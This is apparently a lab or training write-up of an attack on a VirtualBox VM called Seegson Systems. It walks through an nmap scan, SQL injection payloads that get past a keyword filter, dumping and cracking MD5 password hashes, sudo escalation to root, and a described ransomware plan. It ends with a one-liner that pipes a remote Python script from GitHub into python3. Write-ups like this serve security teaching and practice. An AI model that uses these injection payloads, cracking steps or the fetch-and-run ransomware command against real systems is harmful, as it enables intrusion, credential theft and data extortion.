# Seegson Systemms draft

The VM is assigned to ip: 192.168.56.107

## Scanning

I will run an nmap scan on ip to find open ports `nmap 192.168.56.107`:

``` 
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-30 14:47 -0500
Nmap scan report for 192.168.56.107
Host is up (0.0036s latency).
Not shown: 997 closed tcp ports (reset)

PORT     STATE    SERVICE
22/tcp   filtered ssh
80/tcp   open     http
3128/tcp open     squid-http
MAC Address: 08:00:27:3D:EE:D7 (Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 1.95 seconds
```

I check these ports for their specific version `nmap 192.168.56.107 -p 22,80,3128 -sV`:

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-30 15:39 -0500
Nmap scan report for 192.168.56.107
Host is up (0.00092s latency).

PORT     STATE    SERVICE    VERSION
22/tcp   filtered ssh
80/tcp   open     http       Apache httpd 2.2.22 ((Debian))
3128/tcp open     http-proxy Squid http proxy 3.1.20
MAC Address: 08:00:27:3D:EE:D7 (Oracle VirtualBox virtual NIC)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 13.17 seconds
```

The web server looks to be running apache but is also open on 3128 on squid proxy which is a proxy to control traffic / speed up responses. 

## Testing

When visiting the http webserver you are met with a basic login screen:

![login page](image.png)

Entering any basic incorrect details sends you to /login.php which just displays the text Login Failed. There doesn't seem to be much user validation though since you do not need to enter a valid email in the email section and can also leave fields blank so I will test `' test` in the email input with a blank password to check if there is validation against special characters.

This results in a different response verifying the database runs off MySQL and is prone to injection:

```
There was an error running the query [You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near 'test' and password=''' at line 1]
```

This also reveals some of the SQL statement that could potentially be used to help me but first I will test a common payload `' OR 1=1 -- `:

```
There was an error running the query [You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '11 ' and password=''' at line 1]
```

It appears to have editted my input as from the previous example i was expecting to see similar to `near 'OR1=1--` if it didn't work but instead shows only the two 1's. I will try to find how many columns are in the table instead with `' ORDER BY 1-- `:

```
There was an error running the query [You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near 'DER BY 1 ' and password=''' at line 1]
```

This confirms it is removing certain combinations of letters and symbols used in common payloads specifically at least `OR` and `--` though it still allows O, R and - individually. 

It also blocks % and anything that follows without a whitespace unless something is before it. It is not case sensitive and blocks most logical operators like `AND, OR, LIKE, NOT` which i can tell from it being removed from the error message. However it does allow # in order to comment as `' #` results in a login failed screen rather than an error.

I suspect the SQL looks something like this after my input:

```
SELECT * FROM users WHERE email = ' ' # ' AND password = '';
```

where # now comments the rest of the statement so it no longer requires the password. But we don't have a valid email either so we must try a query that returns true without any of the blocked operators. 

Since `|` is also filtered, i will use `' ^ 1 #` which gives a login failed. This proves that the syntax is valid but I am unsure as to why it's still rejected considering `''` is not an actual email. I also tried `' ^ 1 LIMIT 1 #` just incase it needed exactly one row not more but this gave invalid too.

I will try to map the database now to learn more about why this is not working, starting with `' OORRDER BY 1 #` and incrementing the number to find the number. The OR in ORDER was getting stripped to DER so I am using OORRDER which gets converted to ORDER once stripped. Doing this for 1-3 gives login failed but when i try `' OORRDER BY 4 #` I get:
```
There was an error running the query [Unknown column '4' in 'order clause']
```

This shows there are 3 columns in the table so I will try to use 3 values for the input using the same trick for SELECT:

`' UNION SELSELECTECT NULL, NULL, NULL #` gives

```
There was an error running the query [You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near 'NULL NULL #' and password=''' at line 1]
```

This means that commas also get stripped so I will have to use a creative way of combining clauses using JOIN:

`' UNION SELSELECTECT * FROM (SELSELECTECT NULL)a JOIN (SELSELECTECT NULL)b JOIN (SELSELECTECT NULL)c #` unlocks

![valid login screen](image-1.png)

## Mapping

Testing `' UNION SELSELECTECT * FROM (SELSELECTECT 1)a JOIN (SELSELECTECT 2)b JOIN (SELSELECTECT 3)c #` shows that column 2 is the username and 1 and 3 have no visible affect. The page shows why the previous payload was likely not functioning as the accounts have been terminated so now we need to find a valid username and password that can likely be used to SSH into the server. I will adjust the payload by changing the value 2 to information i want to gain about the database, I will start with the version using `@@version` in place of `2` to get `5.5.35-0+wheezy1`. `user()` gives `root@localhost` and `table_name FROM information_schema.tables WHERE table_schema LIKE database()` gives `login` which is the table name.

I now want to find the column headers from the table so I will swap 2 for ` column_name FROM infoorrmation_schema.columns WHERE table_name LIKE 'login' LIMIT 1 OFFSET 0`, iterating the offset to find all 3 columns. Doing so finds `id`, `email`, `password` which makes sense. I will now get the actual values for the email and password from the table using `email FROM login LIMIT 1 OFFSET 0` for b going through finding 3 emails with their associated password using similar method.

| id  | email                 | password                         |
|-----|-----------------------|----------------------------------|
| 1   | amanda@seegson.com    | 958152288f2d2303ae045cffc43a02cd |
| 2   | josiah@seegson.com    | e00cf25ad42683b3df678c61f42c6bda |
| 3   | sebastian@seegson.com | 5b1b68a9abf4d2cd155c81a9225fd158 |

The passwords appear to be hashed with an MD5 hash since its 32 hexidecimal characters long so I will check if any of them have been cracked before. I will store the hashes in hash.txt then run john the ripper on it `john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt`:

```
Using default input encoding: UTF-8
Loaded 3 password hashes with no different salts (Raw-MD5 [MD5 128/128 SSE2 4x3])
Warning: no OpenMP support for this hash type, consider --fork=2
Press 'q' or Ctrl-C to abort, almost any other key for status
555555           (?)     
admin1           (?)     
MYSECRET         (?)     
3g 0:00:00:00 DONE (2026-11-30 23:05) 13.63g/s 9604Kp/s 9604Kc/s 9793KC/s Machelle..MYOSHA
Use the "--show --format=Raw-MD5" options to display all of the cracked passwords reliably
Session completed. 
```
## Escalating

I will now login directly using amanda's password `MYSECRET` and look around.

![amanda directory](image-2.png)

Amanda doesn't have administrator access so I cannot access sara or william's account and the accounts I do have access to have nothing of interest inside. I will try to find more information about the accounts on the server first checking if any have sudo permissions `grep -E 'sudo' /etc/group`:

```
sudo:x:27:josiah
```

So josiah has administrator priviledges which makes sense considering his password is `admin1`. I will log into this account and use sudo to change the password of root using `sudo passwd root`, now I will log into root to gain full access.

![root](image-3.png)

## Impact

As part of the task I can now create a ransomware to encrypt all their valuable files. I will try to do this recursively by having a list of directories I do not touch as they are needed for the machine to even run and then I recursively call the encrypt function if it's not one of them. This will make it so that it reaches all non-essential files and then for a chosen list of file types I can choose to encrypt them using a unique random fast AES for each which its key is then encrypted using the more secure RSA encryption. I then write the ransom note everywhere so that they know what to do. I will do this in a python file: [ransom.py](ransom.py)

I could then run this on the linux server in one line once I make the file public on a github repo:

```
sudo apt-get update && sudo apt-get install -y python3-pip && pip3 install cryptography && curl -s https://github.com/Maniiic/CyberSecurity-Reports/ransom.py | python3 -
```

The files would then be successfully encrypted and therefore the ransom would be complete.